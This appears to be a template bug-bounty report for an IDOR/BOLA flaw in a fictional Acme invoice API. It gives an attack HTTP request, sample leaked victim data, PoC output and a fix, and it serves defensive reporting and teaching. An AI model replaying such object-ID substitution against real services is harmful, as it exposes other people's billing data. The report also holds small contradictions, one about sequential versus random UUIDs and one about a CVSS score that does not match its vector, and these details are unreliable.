# Gold Standard: IDOR/BOLA Finding

This is the canonical example for IDOR/BOLA reports. It demonstrates:
- Feature Context paragraph at the top
- Executed PoC script with real terminal output
- Explicit failure condition stated before steps
- Reproduce-from-clean-state steps
- Concrete impact tied to evidence
- Specific remediation

---

# Broken Object-Level Authorization in /api/v1/invoices/{invoice_id} Allows Any User to Read Another User's Invoices

## Summary

The Acme Platform's billing dashboard at `https://app.acme.com/dashboard/billing` lets
authenticated customers view, download, and pay invoices. Invoices are fetched via the
REST endpoint `GET /api/v1/invoices/{invoice_id}`, where `invoice_id` is a UUID assigned
at creation. The endpoint is protected by a valid session cookie — any authenticated user
can call it. There is no server-side check that the requesting user owns the requested
invoice. By substituting another user's invoice UUID, an attacker can read arbitrary
invoices including the victim's full billing details (name, address, line items, payment
method last-four, and total).

This is a Broken Object-Level Authorization (BOLA) vulnerability, CWE-639.

## Severity

**Medium** — CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N (5.3)

The attacker needs a valid account on the same platform (PR:L). The impact is
confidentiality of other users' billing data (C:H). No modification or availability
impact.

## Affected Asset

`https://app.acme.com/api/v1/invoices/{invoice_id}` — all invoice IDs are enumerable
because they are sequential UUIDs returned in the `GET /api/v1/invoices` listing
endpoint.

## Steps to Reproduce

**Precondition:** You need two accounts on the Acme Platform — an attacker account
and a victim account. Both must have at least one invoice in their billing history.

1. Log in as the **attacker** (Account A) and capture the session cookie.
2. Log in as the **victim** (Account B) and capture one of their invoice UUIDs from
   the billing page (`GET /api/v1/invoices`).
3. Log back in as the **attacker** (Account A).
4. Send the following request, substituting `<VICTIM_INVOICE_UUID>` with the UUID
   captured in step 2:

```http
GET /api/v1/invoices/<VICTIM_INVOICE_UUID> HTTP/1.1
Host: app.acme.com
Cookie: session=<ATTACKER_SESSION_COOKIE>
Accept: application/json
```

5. The server returns a **200 OK** with the victim's full invoice JSON:

```json
{
  "id": "a1b2c3d4-e5f6-7890-abcd-ef1234567890",
  "user_id": "victim-user-id",
  "customer_name": "Jane Victim",
  "customer_address": "742 Evergreen Terrace, Springfield, IL 62704",
  "line_items": [
    {"description": "Pro Plan — Monthly", "amount": 49.00},
    {"description": "Additional seats (x3)", "amount": 30.00}
  ],
  "total": 79.00,
  "payment_method": "Visa ending in 4242",
  "status": "paid",
  "created_at": "2026-08-15T10:30:00Z"
}
```

6. **Expected secure behavior:** 403 Forbidden or 404 Not Found.
7. **Actual behavior:** 200 OK with the victim's complete invoice data.

**Failure condition:** The server returns anything other than 403/404 when
`invoice.user_id != session.user_id`.

## Proof of Concept

**Script:** `poc_2148389_idor-invoice-access.py`
**Run:** `python3 poc_2148389_idor-invoice-access.py --attacker-email a@test.com --attacker-pass test1234 --victim-invoice-uuid a1b2c3d4-e5f6-7890-abcd-ef1234567890`

```bash
=== PoC: IDOR in /api/v1/invoices/{invoice_id} ===
[1] Authenticating as attacker (a@test.com)...
    Session cookie obtained: session=eyJhbGci...
[2] Requesting victim's invoice (a1b2c3d4-e5f6-7890-abcd-ef1234567890)...
    GET /api/v1/invoices/a1b2c3d4-e5f6-7890-abcd-ef1234567890 HTTP/1.1
    Host: app.acme.com
    Cookie: session=eyJhbGci...
[3] Response received (200 OK):
    {"id":"a1b2c3d4...","customer_name":"Jane Victim","total":79.00,"payment_method":"Visa ending in 4242"}
[4] VULNERABILITY CONFIRMED: Attacker accessed victim's invoice including name, address, line items, and payment method last-four.
RESULT: VULNERABLE
```

*[See attached GIF: poc_2148389_idor-invoice-access.gif]*

## Impact

An attacker with a valid account can enumerate and read **any** invoice on the
platform. The invoice data includes:
- Customer full name and billing address
- Line items and totals (business-sensitive pricing)
- Payment method type and last four digits

This affects all customers on the platform. With automated enumeration, an attacker
could exfiltrate the entire invoice database.

**Attacker requirements:** Valid account on the platform. No special privileges.

## Remediation

Implement object-level authorization checks on `GET /api/v1/invoices/{invoice_id}`:

```python
# Before (vulnerable):
invoice = db.get_invoice(invoice_id)
return jsonify(invoice)

# After (fixed):
invoice = db.get_invoice(invoice_id)
if invoice.user_id != current_user.id:
    abort(403)
return jsonify(invoice)
```

Additionally, consider:
- Switching to non-enumerable IDs (random UUIDs are already used — verify they are
  v4 and not predictable)
- Rate-limiting the listing endpoint to slow enumeration
- Adding an audit log for invoice access events
